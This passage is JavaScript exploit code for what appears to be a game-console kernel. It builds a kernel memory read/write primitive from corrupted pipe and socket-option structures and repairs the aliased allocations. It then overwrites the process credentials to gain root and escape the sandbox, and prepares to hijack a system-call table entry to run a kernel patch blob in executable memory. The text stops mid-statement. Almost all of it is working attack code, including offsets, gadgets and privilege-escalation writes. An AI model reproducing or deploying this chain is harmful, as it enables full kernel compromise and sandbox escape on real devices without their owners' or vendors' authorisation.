this.pipeBacking.add32(byteOffset), 4);
return this.view.dv.getFloat32(0, littleEndian);
}
getFloat64(byteOffset, littleEndian = false) {
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 8);
return this.view.dv.getFloat64(0, littleEndian);
}
getInt8(byteOffset) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 1);
return this.view.dv.getInt8(0);
}
getInt16(byteOffset, littleEndian = false) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 2);
return this.view.dv.getInt16(0, littleEndian);
}
getInt32(byteOffset, littleEndian = false) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 4);
return this.view.dv.getInt32(0, littleEndian);
}
getUint8(byteOffset) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 1);
return this.view.dv.getUint8(0);
}
getUint16(byteOffset, littleEndian = false) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 2);
return this.view.dv.getUint16(0, littleEndian);
}
getUint32(byteOffset, littleEndian = false) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 4);
return this.view.dv.getUint32(0, littleEndian);
}
getBInt(byteOffset, littleEndian = false) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
this.pipeBacking.add32(byteOffset), 8);
return littleEndian
? new int64(this.view.dv.getUint32(0, true),
this.view.dv.getUint32(4, true))
: new int64(this.view.dv.getUint32(4, false),
this.view.dv.getUint32(0, false));
}
setFloat32(byteOffset, value, littleEndian = false) {
this.view.u8.fill(0);
this.view.dv.setFloat32(0, value, littleEndian);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 4);
}
setFloat64(byteOffset, value, littleEndian = false) {
this.view.u8.fill(0);
this.view.dv.setFloat64(0, value, littleEndian);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 8);
}
setInt8(byteOffset, value) {
this.view.u8.fill(0);
this.view.dv.setInt8(0, value);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 1);
}
setInt16(byteOffset, value, littleEndian = false) {
this.view.u8.fill(0);
this.view.dv.setInt16(0, value, littleEndian);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 2);
}
setInt32(byteOffset, value, littleEndian = false) {
this.view.u8.fill(0);
this.view.dv.setInt32(0, value, littleEndian);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 4);
}
setUint8(byteOffset, value) {
this.view.u8.fill(0);
this.view.dv.setUint8(0, value);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 1);
}
setUint16(byteOffset, value, littleEndian = false) {
this.view.u8.fill(0);
this.view.dv.setUint16(0, value, littleEndian);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 2);
}
setUint32(byteOffset, value, littleEndian = false) {
this.view.u8.fill(0);
this.view.dv.setUint32(0, value >>> 0, littleEndian);
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 4);
}
setBInt(byteOffset, value, littleEndian = false) {
const v = toI64(value);
this.view.u8.fill(0);
if (littleEndian) {
this.view.dv.setUint32(0, v.low >>> 0, true);
this.view.dv.setUint32(4, v.hi >>> 0, true);
} else {
this.view.dv.setUint32(0, v.hi >>> 0, false);
this.view.dv.setUint32(4, v.low >>> 0, false);
}
this.kwrite(this.pipeBacking.add32(byteOffset),
this.dvBacking, 8);
}
}
function kview(addr) {
kv.pipeBacking = addr;
return kv;
}
const FILEDESCENT_SIZE_KV = 8;
function fget(fd) {
return kview(kFdtOfiles)
.getBInt(fd * FILEDESCENT_SIZE_KV, true);
}
kv = new KernelView(masterPipe, slavePipe);
mark("KERNELVIEW", "built on master "
+ masterPipe + " / slave " + slavePipe
+ ", pipebuf scratch at " + kv.pipeBuf.addr
+ ", 8-byte view at " + kv.dvBacking);
const kvCv = kview(evfCv).getBInt(0, true);
let kvStr = "";
for (let i = 0; i < 8; ++i) {
const c = kv.view.dv.getUint8(i);
if (!c) break;
kvStr += String.fromCharCode(c);
}
mark("KV-READ", evfCv + " -> " + kvCv
+ "  as text: '" + kvStr + "'");
check("kernelview-reads-kernel-memory-evf",
kvStr === "evf cv", "got '" + kvStr + "'");
const fpM = fget(masterPipe[0]);
const fpS = fget(slavePipe[0]);
const dM = kview(fpM).getBInt(0, true);
const dS = kview(fpS).getBInt(0, true);
mark("KV-FGET", "master fp " + fpM + " (kread8 said "
+ pipeMFp + "), f_data " + dM
+ " (kread8 said " + pipeM + ")");
mark("KV-FGET", "slave  fp " + fpS + " (kread8 said "
+ pipeSFp + "), f_data " + dS
+ " (kread8 said " + pipeS + ")");
check("pipes-ofiles-entries-match"
+ "socket option read",
sameI64(fpM, pipeMFp) && sameI64(fpS, pipeSFp)
&& sameI64(dM, pipeM) && sameI64(dS, pipeS),
"two independent primitives, same four "
+ "kernel pointers");
const mCnt = kview(pipeM).getUint32(0, true);
const mIn = kview(pipeM).getUint32(4, true);
const mOut = kview(pipeM).getUint32(8, true);
const mSize = kview(pipeM).getUint32(0x0c, true);
const mBuf = kview(pipeM).getBInt(0x10, true);
mark("KV-PIPEBUF", "master cnt=" + mCnt + " in=" + mIn
+ " out=" + mOut + " size=0x" + mSize.toString(16)
+ " buffer=" + mBuf);
check("master-pipebuf-aimed-slave"
+ "struct pipe",
mSize === PIPE_PAGE && sameI64(mBuf, pipeS),
"want size=0x" + PIPE_PAGE.toString(16)
+ " buffer=" + pipeS);
check("master-pipe-drained-between-flushes",
mCnt === 0 && mIn === 0 && mOut === 0,
"cnt=" + mCnt + " in=" + mIn + " out=" + mOut
+ " -- anything else and flush() is walking "
+ "forward, which the pre-flight said it "
+ "does not");
if (kbase) {
const ELF_N = 0x100;
const ehdr = alloc(ELF_N);
ehdr.u8.fill(0);
const gotN = kv.kread(ehdr.addr, kbase, ELF_N);
const magic = ehdr.dv.getUint32(0, true) >>> 0;
const eiClass = ehdr.dv.getUint8(4);
const eType = ehdr.dv.getUint16(0x10, true);
const eMachine = ehdr.dv.getUint16(0x12, true);
const eEntry = new int64(ehdr.dv.getUint32(0x18, true),
ehdr.dv.getUint32(0x1c, true));
mark("KV-BULK", gotN + "/" + ELF_N
+ " bytes from " + kbase + " in ONE read(2): "
+ hexBytes(ehdr.u8.subarray(0, 16)));
mark("KV-ELF", "magic=" + hx(magic)
+ " ei_class=" + eiClass + " e_type=" + eType
+ " e_machine=" + hx(eMachine)
+ " e_entry=" + eEntry);
check("read2-pulled-whole-kernel-elf"
+ "header out of kernel memory",
gotN === ELF_N && magic === ELF_MAGIC
&& eiClass === 2 && eMachine === 0x3e
&& (eType === 2 || eType === 3),
"read " + gotN + " bytes, magic " + hx(magic));
} else {
mark("KV-BULK-SKIPPED", "stage 6 found no "
+ "kernel base, so there is no address "
+ "known to have 0x100 mapped bytes");
}
const tcAddr = reqs1Aligned.add32(PKTOPTS_TCLASS);
function tclassGet() {
tcBuf.u8.fill(0);
tcLen.dv.setInt32(0, 4, true);
const r = sc(SYS.getsockopt, pktoptsTwins[0],
IPPROTO_IPV6, IPV6_TCLASS,
tcBuf.addr, tcLen.addr).i32;
return r === 0 ? (tcBuf.dv.getUint32(0, true) >>> 0)
: -1;
}
const tcSock0 = tclassGet();
const tcKv0 = kview(tcAddr).getUint32(0, true) >>> 0;
mark("KV-TCLASS", "socket says " + hx(tcSock0)
+ ", kv says " + hx(tcKv0) + " at " + tcAddr);
check("kv-getsockoptipv6_tclass-read"
+ "same kernel word", tcSock0 !== -1
&& tcSock0 === tcKv0,
tcSock0 === -1 ? "getsockopt failed, so this "
+ "witness is unavailable" : "");
const KV_WITNESS = 0x4b565701;
kview(tcAddr).setUint32(0, KV_WITNESS, true);
const tcSock1 = tclassGet();
const tcKv1 = kview(tcAddr).getUint32(0, true) >>> 0;
mark("KV-WRITE", "wrote " + hx(KV_WITNESS)
+ " at " + tcAddr + "; socket now says "
+ hx(tcSock1) + ", kv says " + hx(tcKv1));
check("kernel-word-written-through-pipes"
+ "read back by the KERNEL, not by us",
tcSock1 === KV_WITNESS,
"getsockopt(IPV6_TCLASS) returned "
+ hx(tcSock1) + " -- this is the proof that "
+ "the write reached real kernel memory");
check("kv-reads-write", tcKv1 === KV_WITNESS,
hx(tcKv1));
if (tcSock0 !== -1) {
kview(tcAddr).setUint32(0, tcSock0, true);
const tcSock2 = tclassGet();
check("witness-field-restored",
tcSock2 === tcSock0,
hx(tcSock2) + " want " + hx(tcSock0));
}
const scratch = reqs1Aligned.add32(8);
const magic64 = new int64(0x4b565701, 0xc0de4e01);
kview(scratch).setBInt(0, magic64, true);
const back64 = kview(scratch).getBInt(0, true);
mark("KV-RW64", "wrote " + magic64 + " at " + scratch
+ ", read " + back64);
check("8-byte-kernel-round-trip-through",
sameI64(back64, magic64), back64.toString());
kview(scratch).setBInt(0, 0, true);
let fastMs = 0;
{
const t0 = Date.now();
for (let i = 0; i < 32; ++i)
kview(evfCv).getBInt(0, true);
fastMs = Date.now() - t0;
}
let pageMs = 0, pageN = 0;
if (kbase) {
const big = alloc(0x1000);
const t0 = Date.now();
for (let i = 0; i < 8; ++i)
pageN += kv.kread(big.addr, kbase, 0x1000);
pageMs = Date.now() - t0;
}
const fastBps = Math.round(32 * 8 * 1000
/ Math.max(1, fastMs));
mark("KV-BENCH", "32 eight-byte reads in " + fastMs
+ " ms = " + fastBps + " bytes/s   (socket "
+ "options managed " + slowBps + " bytes/s)");
if (pageN)
mark("KV-BENCH-BULK", pageN + " bytes in "
+ pageMs + " ms = "
+ Math.round(pageN * 1000 / Math.max(1, pageMs))
+ " bytes/s in 0x1000-byte reads");
mark("KV-STATS", kv.flushes + " flushes, "
+ kv.bytesRead + " bytes read, "
+ kv.bytesWritten + " bytes written");
const kvLive = kvStr === "evf cv"
&& tcSock1 === KV_WITNESS;
if (kvLive)
mark("KERNELVIEW-LIVE", "kv is the primitive "
+ "now. ip6po_pktinfo is not needed again "
+ "-- which is exactly what makes the "
+ "repair below possible: every write it "
+ "needs goes through the pipes.");
if (!kvLive) {
mark("REPAIR-SKIPPED", "kv did not prove out, "
+ "so stage 7 has no write primitive it "
+ "can trust. Nothing is repaired and "
+ "nothing is closed.");
} else {
state("stage 7: repairing the aliases...", "warn");
const PKTOPTS_M = 0x00;
const PKTOPTS_RTHDR = 0x68;
const FILE_F_COUNT = 0x28;
function fhold(fp) {
const before = kview(fp).getInt32(FILE_F_COUNT, true);
let after = before;
for (let bump = 1; bump <= 4; ++bump) {
kview(fp).setInt32(FILE_F_COUNT,
before + bump, true);
after = kview(fp).getInt32(FILE_F_COUNT, true);
if (after > before && after >= 2) break;
}
return { before: before, after: after };
}
function getIn6pOutputopts(fd) {
const fp = fget(fd);
if (!kptr(fp)) return null;
const fData = kview(fp).getBInt(0, true);
if (!kptr(fData)) return null;
const soPcb = kview(fData).getBInt(0x18, true);
if (!kptr(soPcb)) return null;
const o = kview(soPcb).getBInt(0x118, true);
return kptr(o) ? o : null;
}
const optsA = getIn6pOutputopts(pktoptsTwins[0]);
const optsB = getIn6pOutputopts(pktoptsTwins[1]);
const fdC = twinSocks.length ? twinSocks[0] : -1;
const optsC = fdC > 0 ? getIn6pOutputopts(fdC) : null;
const pktinfoA = optsA
? kview(optsA).getBInt(PKTOPTS_PKTINFO, true) : null;
const rthdrB = optsB
? kview(optsB).getBInt(PKTOPTS_RTHDR, true) : null;
const rthdrC = optsC
? kview(optsC).getBInt(PKTOPTS_RTHDR, true) : null;
mark("REPAIR-WALK", "fd " + pktoptsTwins[0]
+ " in6p_outputopts=" + (optsA || "null")
+ "   want " + reqs1Aligned);
mark("REPAIR-WALK", "fd " + pktoptsTwins[1]
+ " ip6po_rthdr=" + (rthdrB || "null")
+ "   want " + reqs1Aligned);
mark("REPAIR-WALK", "fd " + fdC
+ " ip6po_rthdr=" + (rthdrC || "null")
+ "   want " + reqs2Addr);
mark("REPAIR-WALK", "fd " + pktoptsTwins[0]
+ " ip6po_pktinfo=" + (pktinfoA || "null")
+ "   want " + pipeM.add32(8)
+ " (master's pipebuf.out)");
const walkA = !!optsA && sameI64(optsA, reqs1Aligned);
const walkB = !!rthdrB && sameI64(rthdrB, reqs1Aligned);
const walkC = !!rthdrC && sameI64(rthdrC, reqs2Addr);
const walkP = !!pktinfoA && sameI64(pktinfoA, pipeM.add32(8));
check("socket-walk-lands-chunk-stage"
+ "leaked, from both owners", walkA && walkB,
walkA && walkB ? "in6p_outputopts and the twin's "
+ "ip6po_rthdr are the same allocation, and it "
+ "is the one the aio_entry named"
: "walkA=" + walkA + " walkB=" + walkB);
check("0x80-chunk-second-owner-where"
+ "said it is", walkC,
walkC ? "" : "twinSocks[0]=" + fdC
+ " rthdr=" + (rthdrC || "null"));
check("ip6po_pktinfo-points-master-pipebuf",
walkP, walkP ? "" : "so this is not the pktopts "
+ "the pipe primitive was built on");
kview(reqs1Aligned).setBInt(8, 0, true);
const chunkX = alloc(0x100);
chunkX.u8.fill(0);
const auditN = kv.kread(chunkX.addr, reqs1Aligned, 0x100);
const dirtyWords = [];
for (let o = 8; o < 0x100; o += 8) {
if (o === PKTOPTS_PKTINFO) continue;
if (o === PKTOPTS_TCLASS) continue;
const lo = chunkX.dv.getUint32(o, true) >>> 0;
const hi = chunkX.dv.getUint32(o + 4, true) >>> 0;
if (lo || hi) dirtyWords.push("+0x" + o.toString(16)
+ "=" + new int64(lo, hi));
}
mark("REPAIR-AUDIT", auditN + " bytes of the aliased "
+ "pktopts read back; head "
+ hexBytes(chunkX.u8.subarray(0, 16))
+ "   tclass=" + hx(chunkX.dv.getUint32(PKTOPTS_TCLASS, true))
+ "   non-zero elsewhere: "
+ (dirtyWords.length ? dirtyWords.join(" ") : "none"));
const auditOk = auditN === 0x100 && dirtyWords.length === 0;
check("nothing-ip6_clearpktopts-will-free"
+ "chunk is a pointer", auditOk,
auditOk ? "every word zero except the rthdr header, "
+ "ip6po_pktinfo and ip6po_tclass"
: "a non-zero word here becomes a free() of "
+ "whatever it points at");
const canRepair = walkA && walkB && walkC && walkP
&& auditOk;
if (!canRepair) {
mark("REPAIR-REFUSED", "the repair was NOT "
+ "attempted. Nothing was written and nothing "
+ "will be closed -- an unverified repair is "
+ "worse than none, because it turns a known "
+ "reboot into an unknown one.");
} else {
const pipeFds = [masterPipe[0], masterPipe[1],
slavePipe[0], slavePipe[1]];
const expectFp = [pipeMFp, null, pipeSFp, null];
let held = 0;
const holdLog = [];
for (let i = 0; i < pipeFds.length; ++i) {
const fp = fget(pipeFds[i]);
if (!kptr(fp)) {
holdLog.push(pipeFds[i] + ":fp=" + fp);
continue;
}
if (expectFp[i] && !sameI64(fp, expectFp[i])) {
holdLog.push(pipeFds[i] + ":fp=" + fp
+ " != " + expectFp[i]);
continue;
}
const probe = kview(fp).getInt32(FILE_F_COUNT, true);
if (!(probe >= 1 && probe <= 16)) {
holdLog.push(pipeFds[i] + ":f_count=" + probe
+ " implausible");
continue;
}
const h = fhold(fp);
holdLog.push(pipeFds[i] + ":" + h.before
+ "->" + h.after);
if (h.after > h.before && h.after >= 2) held++;
}
mark("PIPE-REFCNT", holdLog.join("  "));
check("four-pipe-files-hold"
+ "reference", held === 4,
held + "/4 -- without this, closing the master "
+ "pipe kmem_frees slave's struct pipe, and "
+ "closing the slave frees whatever address its "
+ "pipebuf last pointed at");
const masterOne = holdLog.slice(0, 2).every(
function (s) { return /:1->/.test(s); });
check("f_count-read-1-master-fds"
+ "what one fd and no other holder gives",
masterOne, masterOne
? "so 0x28 is f_count. The slave pair reads "
+ "high because kv's own read(slave[0]) and "
+ "write(slave[1]) hold it while they work."
: holdLog.join(" ") + " -- if these are not "
+ "small reference counts, 0x28 is the wrong "
+ "field and the hold is corrupting "
+ "something else");
kview(optsA).setBInt(PKTOPTS_PKTINFO, 0, true);
kview(optsA).setBInt(PKTOPTS_M, 0, true);
kview(optsB).setBInt(PKTOPTS_RTHDR, 0, true);
kview(optsC).setBInt(PKTOPTS_RTHDR, 0, true);
const backA = kview(optsA).getBInt(PKTOPTS_PKTINFO, true);
const backM = kview(optsA).getBInt(PKTOPTS_M, true);
const backB = kview(optsB).getBInt(PKTOPTS_RTHDR, true);
const backC = kview(optsC).getBInt(PKTOPTS_RTHDR, true);
const zeroed = function (v) {
return !!v && v.low === 0 && v.hi === 0;
};
mark("REPAIR-WRITE", "ip6po_pktinfo=" + backA
+ " ip6po_m=" + backM
+ " twin rthdr=" + backB
+ " 0x80 rthdr=" + backC);
const cleared = zeroed(backA) && zeroed(backM)
&& zeroed(backB) && zeroed(backC);
check("second-owner-reads-null"
+ "pointer", cleared,
cleared ? "chunk X is freed once, by fd "
+ pktoptsTwins[0] + "; chunk Y is freed by "
+ "nobody and leaks 0x80 bytes"
: "at least one pointer did not clear");
chunkX.u8.fill(0);
kv.kread(chunkX.addr, reqs1Aligned, 0x100);
let leftover = 0;
for (let o = 0; o < 0x100; o += 8) {
if (o === PKTOPTS_TCLASS) continue;
if ((chunkX.dv.getUint32(o, true) >>> 0)
|| (chunkX.dv.getUint32(o + 4, true) >>> 0))
leftover++;
}
check("aliased-pktopts-entirely-zero"
+ "except its tclass", leftover === 0,
leftover + " non-zero word(s) left -- head "
+ hexBytes(chunkX.u8.subarray(0, 16)));
repaired = held === 4 && cleared && leftover === 0;
mark(repaired ? "REPAIR-DONE" : "REPAIR-PARTIAL",
repaired
? "every doubly-owned allocation now has "
+ "exactly one owner. cleanup() is "
+ "unlocked."
: "the teardown stays locked; the reboot "
+ "banner is still correct.");
if (repaired) {
pipeFdsHeld = pipeFds.slice();
kvProbe = function () {
const w = kview(evfCv).getBInt(0, true);
let s = "";
for (let i = 0; i < 8; ++i) {
const c = kv.view.dv.getUint8(i);
if (!c) break;
s += String.fromCharCode(c);
}
return { word: w, str: s };
};
}
}
if (!repaired) {
mark("JAILBREAK-SKIPPED", "the repair did not "
+ "verify, so this run is already going to "
+ "ask for a reboot. Doing more kernel "
+ "writes on top of that is how a clean "
+ "failure becomes a panic.");
} else try {
state("stage 8: jailbreak...", "warn");
const P_LIST_NEXT = 0x00, P_LIST_PREV = 0x08;
const P_UCRED = 0x40, P_FD = 0x48, P_PID = 0xb0;
const CR_UID = 0x04, CR_RUID = 0x08, CR_SVUID = 0x0c;
const CR_NGROUPS = 0x10, CR_RGID = 0x14, CR_SVGID = 0x18;
const CR_PRISON = 0x30, CR_SCEAUTHID = 0x58;
const CR_SCECAPS1 = 0x60, CR_SCECAPS0 = 0x68;
const CR_SCEATTR0 = 0x83;
const FD_RDIR = 0x10, FD_JDIR = 0x18;
const KERNEL_PID = 0;
const SYSCORE_AUTHID = new int64(0x00000007, 0x48000000);
let walk = curproc, steps = 0, allproc = null;
while (steps < 4096) {
if (inImageAddr(walk)) { allproc = walk; break; }
if (!kptr(walk)) break;
walk = kview(walk).getBInt(P_LIST_PREV, true);
steps++;
}
mark("ALLPROC", (allproc || "NOT FOUND")
+ "   after " + steps + " le_prev step(s) "
+ "back from " + curproc
+ (allproc && kbase ? "   = kernel_base + 0x"
+ (allproc.low - kbase.low >>> 0).toString(16)
: ""));
check("allproc-reached-by-walking-p_list"
+ "backwards", !!allproc,
allproc ? "it is a kernel image address, "
+ "which is what &allproc must be"
: "the walk left the proc list");
const procs = [];
function pfind(pid) {
if (!allproc) return null;
let p2 = kview(allproc).getBInt(0, true);
for (let n = 0; n < 4096; ++n) {
if (!p2 || !kptr(p2)) return null;
const q = kview(p2).getInt32(P_PID, true);
if (n < 8) procs.push(q);
if (q === pid) return p2;
p2 = kview(p2).getBInt(P_LIST_NEXT, true);
if (!p2 || p2.low === 0 && p2.hi === 0)
return null;
}
return null;
}
const selfProc = pfind(myPid);
const kProc = pfind(KERNEL_PID);
mark("PFIND", "pid " + myPid + " -> "
+ (selfProc || "null") + "   pid 0 -> "
+ (kProc || "null")
+ "   first pids on the list: " + procs.slice(0, 8));
check("pfind-found-proc"
+ "one the sigio named",
!!selfProc && sameI64(selfProc, curproc),
selfProc ? selfProc + " vs " + curproc
: "not found -- allproc or p_pid is wrong");
check("pfind-found-kernel-proc-pid",
!!kProc && kptr(kProc),
kProc ? kProc.toString() : "not found");
if (selfProc && sameI64(selfProc, curproc) && kProc) {
const uidBefore = sc(SYS.getuid).i32;
const setuidBefore = sc(SYS.setuid, 0).i32;
const uidAfterTry = sc(SYS.getuid).i32;
mark("PRE-JAILBREAK", "getuid=" + uidBefore
+ "  setuid(0)=" + setuidBefore
+ "  getuid=" + uidAfterTry);
check("process-unprivileged-before"
+ "the patch", uidBefore !== 0
&& setuidBefore === -1,
"uid " + uidBefore + ", setuid(0) refused "
+ "-- exactly the test main.js:109 uses "
+ "to decide whether to jailbreak");
const pathBuf = alloc(0x40);
function tryOpen(path) {
pathBuf.u8.fill(0);
for (let i = 0; i < path.length; ++i)
pathBuf.u8[i] = path.charCodeAt(i);
const fd = sc(SYS.open, pathBuf.addr, 0, 0).i32;
if (fd >= 0) sc(SYS.close, fd);
return fd;
}
const PROBE_PATHS = ["/", "/system",
"/mini-syscore.elf", "/system_ex"];
const before = PROBE_PATHS.map(function (s) {
return s + "=" + tryOpen(s);
});
mark("SANDBOX-BEFORE", before.join("  "));
const pUcred = kview(selfProc).getBInt(P_UCRED, true);
const kUcred = kview(kProc).getBInt(P_UCRED, true);
const prison0 = kview(kUcred).getBInt(CR_PRISON, true);
const pFdb = kview(selfProc).getBInt(P_FD, true);
const kFdb = kview(kProc).getBInt(P_FD, true);
const rootVnode = kview(kFdb).getBInt(FD_RDIR, true);
mark("JAILBREAK-SOURCES", "p_ucred=" + pUcred
+ " kp_ucred=" + kUcred + " prison0=" + prison0
+ " p_fd=" + pFdb + " root_vnode=" + rootVnode);
const srcOk = kptr(pUcred) && kptr(kUcred)
&& kptr(prison0) && kptr(pFdb) && kptr(rootVnode);
check("structure-jailbreak-writes"
+ "through is a kernel pointer", srcOk,
srcOk ? "" : "refusing to write");
if (srcOk) {
kview(pUcred).setInt32(CR_UID, 0, true);
kview(pUcred).setInt32(CR_RUID, 0, true);
kview(pUcred).setInt32(CR_SVUID, 0, true);
kview(pUcred).setInt32(CR_NGROUPS, 1, true);
kview(pUcred).setInt32(CR_RGID, 0, true);
kview(pUcred).setInt32(CR_SVGID, 0, true);
kview(pUcred).setBInt(CR_PRISON, prison0, true);
kview(pUcred).setBInt(CR_SCEAUTHID,
SYSCORE_AUTHID, true);
kview(pUcred).setBInt(CR_SCECAPS1, -1, true);
kview(pUcred).setBInt(CR_SCECAPS0, -1, true);
kview(pUcred).setUint8(CR_SCEATTR0, 0x80);
kview(pFdb).setBInt(FD_RDIR, rootVnode, true);
kview(pFdb).setBInt(FD_JDIR, rootVnode, true);
const back = {
uid: kview(pUcred).getInt32(CR_UID, true),
prison: kview(pUcred).getBInt(CR_PRISON, true),
auth: kview(pUcred).getBInt(CR_SCEAUTHID, true),
caps: kview(pUcred).getBInt(CR_SCECAPS0, true),
attr: kview(pUcred).getUint8(CR_SCEATTR0),
rdir: kview(pFdb).getBInt(FD_RDIR, true)
};
mark("JAILBREAK-WRITE", "cr_uid=" + back.uid
+ " cr_prison=" + back.prison
+ " cr_sceAuthId=" + back.auth
+ " cr_sceCaps[0]=" + back.caps
+ " cr_sceAttr[0]=0x" + back.attr.toString(16)
+ " fd_rdir=" + back.rdir);
check("ucred-reads-patched",
back.uid === 0
&& sameI64(back.prison, prison0)
&& sameI64(back.auth, SYSCORE_AUTHID)
&& back.attr === 0x80
&& sameI64(back.rdir, rootVnode), "");
const uidNow = sc(SYS.getuid).i32;
const euidNow = sc(SYS.geteuid).i32;
const setuidNow = sc(SYS.setuid, 0).i32;
mark("POST-JAILBREAK", "getuid=" + uidNow
+ " geteuid=" + euidNow
+ " setuid(0)=" + setuidNow);
const rooted = uidNow === 0 && setuidNow === 0;
check("kernel-reports-root",
rooted, rooted
? "getuid() went " + uidBefore
+ " -> 0 and setuid(0) went -1 -> 0, "
+ "neither of which userland can fake"
: "uid " + uidNow);
const after = PROBE_PATHS.map(function (s) {
return s + "=" + tryOpen(s);
});
mark("SANDBOX-AFTER", after.join("  "));
const escaped = PROBE_PATHS.some(function (s, i) {
return before[i].endsWith("=-1")
&& !after[i].endsWith("=-1");
});
check("path-unreachable-before"
+ "opens now", escaped,
escaped ? "fd_rdir/fd_jdir now point at "
+ "the kernel's root vnode"
: "no probe path changed -- the app "
+ "sandbox may already have allowed "
+ "all of them, so this proves "
+ "nothing either way");
jailbroken = rooted;
}
}
} catch (e) {
mark("JAILBREAK-THREW", (e && e.message)
? e.message : String(e));
}
const KOFF = offsetsFor(navigator.userAgent).off || {};
const SYSENT_661 = KOFF.k_sysent_661 !== undefined
? KOFF.k_sysent_661 : 0x1109350;
const JMP_RSI_GADGET = KOFF.k_jmp_rsi !== undefined
? KOFF.k_jmp_rsi : 0x71a21;
mark("KOFF", "sysent[661]=0x" + SYSENT_661.toString(16)
+ " jmp[rsi]=0x" + JMP_RSI_GADGET.toString(16)
+ "   source=" + (KOFF.k_sysent_661 !== undefined
? "offsets table" : "built-in 11.00 fallback"));
const PROT_READ = 1, PROT_WRITE = 2, PROT_EXEC = 4;
const MAP_SHARED = 1, MAP_FIXED = 0x10;
const SYS_MMAP = 0x1dd, SYS_JITSHM_CREATE = 0x215;
const SYS_KEXEC = 0x295;
const KEXEC_MAP = new int64(0x20100000, 9);
if (!(jailbroken && kbase && kpatch)) {
mark("KPATCH-SKIPPED", "need root, a kernel base "
+ "and the blob; have root=" + jailbroken
+ " kbase=" + (kbase || "null")
+ " blob=" + (kpatch ? kpatch.length : 0));
} else try {
state("stage 9: kernel patches...", "warn");
const sysent = kbase.add32(SYSENT_661);
const gadget = kbase.add32(JMP_RSI_GADGET);
const gbuf = alloc(8);
gbuf.u8.fill(0);
kv.kread(gbuf.addr, gadget, 8);
const gadgetOk = gbuf.u8[0] === 0xff && gbuf.u8[1] === 0x26;
const wouldExecArgs = gbuf.u8[0] === 0xff
&& gbuf.u8[1] === 0xe6;
mark("KPATCH-GADGET", gadget + " reads "
+ hexBytes(gbuf.u8.subarray(0, 8))
+ "   want ff 26 (jmp qword [rsi])");
check("sysent-replacement-sy_call"
+ "jmp qword [rsi]", gadgetOk,
gadgetOk ? "so syscall 661 transfers to "
+ "args[0], which is the address we pass "
+ "to kexec"
: wouldExecArgs
? "REFUSING -- this is ff e6, `jmp rsi`, "
+ "which would execute the argument array "
+ "itself rather than jump through it"
: "REFUSING -- a wrong sy_call is a panic "
+ "on the next syscall 661");
const syNarg = kview(sysent).getUint32(0, true);
const syCall = kview(sysent).getBInt(8, true);
const syThrcnt = kview(sysent).getUint32(0x2c, true);
mark("KPATCH-SYSENT", sysent + "  sy_narg=" + syNarg
+ " sy_call=" + syCall + " sy_thrcnt=" + syThrcnt);
const sysentOk = syNarg <= 8 && inImageAddr(syCall)
&& syThrcnt <= 8;
check("sysent661-sysent-entry",
sysentOk, sysentOk
? "sy_call points into the kernel image and "
+ "sy_narg is a plausible argument count"
: "REFUSING -- this is not sysent, and "
+ "writing here would corrupt something else");
const site = alloc(8);
const siteLog = [], siteBad = [];
for (let i = 0; i < KPATCH_JMP_SITES.length; ++i) {
const off2 = KPATCH_JMP_SITES[i];
site.u8.fill(0);
kv.kread(site.addr, kbase.add32(off2), 1);
const b = site.u8[0];
const good = (b >= 0x70 && b <= 0x7f) || b === 0xeb;
siteLog.push("0x" + off2.toString(16) + ":"
+ hexByte(b) + (b === 0xeb ? "*" : ""));
if (!good) siteBad.push("0x" + off2.toString(16)
+ "=" + hexByte(b));
}
mark("KPATCH-SITES", siteLog.join(" ")
+ "   (* = already 0xeb)");
const sitesOk = siteBad.length === 0
&& KPATCH_JMP_SITES.length >= 4;
check("site-blob-makes-unconditional"
+ "currently holds a conditional jump", sitesOk,
sitesOk ? "so the blob was built for this kernel "
+ "and kbase agrees with the LSTAR-0x1c0 the "
+ "blob will compute for itself"
: "REFUSING -- " + siteBad.join(" "));
if (!(gadgetOk && sysentOk && sitesOk)) {
mark("KPATCH-REFUSED", "one of the three gates "
+ "failed. sysent was not touched, no memory "
+ "was mapped and nothing was executed.");
} else {
const size = (kpatch.length + 0x3fff) & ~0x3fff;
const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
const execFd = scAny(SYS_JITSHM_CREATE, 0, size,
prot).i32;
const mm = scAny(SYS_MMAP, KEXEC_MAP, size, prot,
MAP_SHARED | MAP_FIXED, execFd, 0);
const mapped = new int64(mm.lo, mm.hi);
mark("KPATCH-MAP", "jitshm_create(0, 0x"
+ size.toString(16) + ", rwx) = " + execFd
+ "   mmap(" + KEXEC_MAP + ") = " + mapped);
const mapOk = execFd >= 0 && mm.i32 !== -1
&& sameI64(mapped, KEXEC_MAP);
check("632-bytes-rwx-memory-address"
+ "the reference uses", mapOk,
mapOk ? "" : "jitshm/mmap refused");
if (mapOk) {
for (let o = 0; o < kpatch.length; o += 8) {
let lo = 0, hi = 0;
for (let k = 0; k < 4; ++k)
lo |= (kpatch[o + k] || 0) << (8 * k);
for (let k = 0; k < 4; ++k)
hi |= (kpatch[o + 4 + k] || 0) << (8 * k);
p.write8(mapped.add32(o),
new int64(lo >>> 0, hi >>> 0));
}
let copied = true;
for (let o = 0; o < kpatch.length && copied;
o += 8) {
const w = p.read8(mapped.add32(o));
for (let k = 0; k < 8; ++k) {
const want = kpatch[o + k];
if (want === undefined) continue;
const got = k < 4
? (w.low >>> (8 * k)) & 0xff
: (w.hi >>> (8 * (k - 4))) & 0xff;
if (got !== want) { copied = false; break; }
}
}
const headBack = p.read8(mapped);
